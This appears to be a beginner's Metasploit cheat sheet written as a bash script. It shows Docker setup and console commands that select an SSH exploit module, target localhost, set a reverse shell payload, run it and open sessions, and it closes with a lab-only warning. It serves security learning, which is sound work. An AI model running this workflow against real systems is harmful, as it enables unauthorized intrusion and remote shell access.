#!/bin/bash

echo "[+] Starting Metasploit Lab Environment..."

docker run -it metasploitframework/metasploit-framework


#################################################
# Metasploit Framework - Installation & Basics #
#################################################

# 1. Check if Docker is installed (recommended way)
docker --version

# 2. Pull Metasploit container
docker pull metasploitframework/metasploit-framework

# 3. Run Metasploit
docker run -it metasploitframework/metasploit-framework

############################################
# If installed locally (Linux/Kali system)
############################################

# Start Metasploit console
msfconsole


#############################
# IMPORTANT MSF COMMANDS
#############################

# Show help
help

# Search for exploits/modules
search ssh
search apache
search windows

# Select a module
use exploit/multi/ssh/sshexec

# Show options for selected module
show options

# Set target IP
set RHOSTS 127.0.0.1

# Set target port
set RPORT 22

# Show payloads
show payloads

# Set payload
set PAYLOAD cmd/unix/reverse

# Run exploit
run

# Or alternative command
exploit


#############################
# SESSION COMMANDS
#############################

# List sessions
sessions

# Interact with session
sessions -i 1


#############################
# BASIC WORKFLOW
#############################

# 1. Scan target (Nmap)
# 2. Identify service (SSH / HTTP / etc.)
# 3. Search exploit in Metasploit
# 4. Configure exploit
# 5. Run in lab environment only

#################################################
# WARNING
#################################################
# Only use on:
# - Localhost
# - Lab machines (Kali / Metasploitable)
# - Authorized systems
#################################################
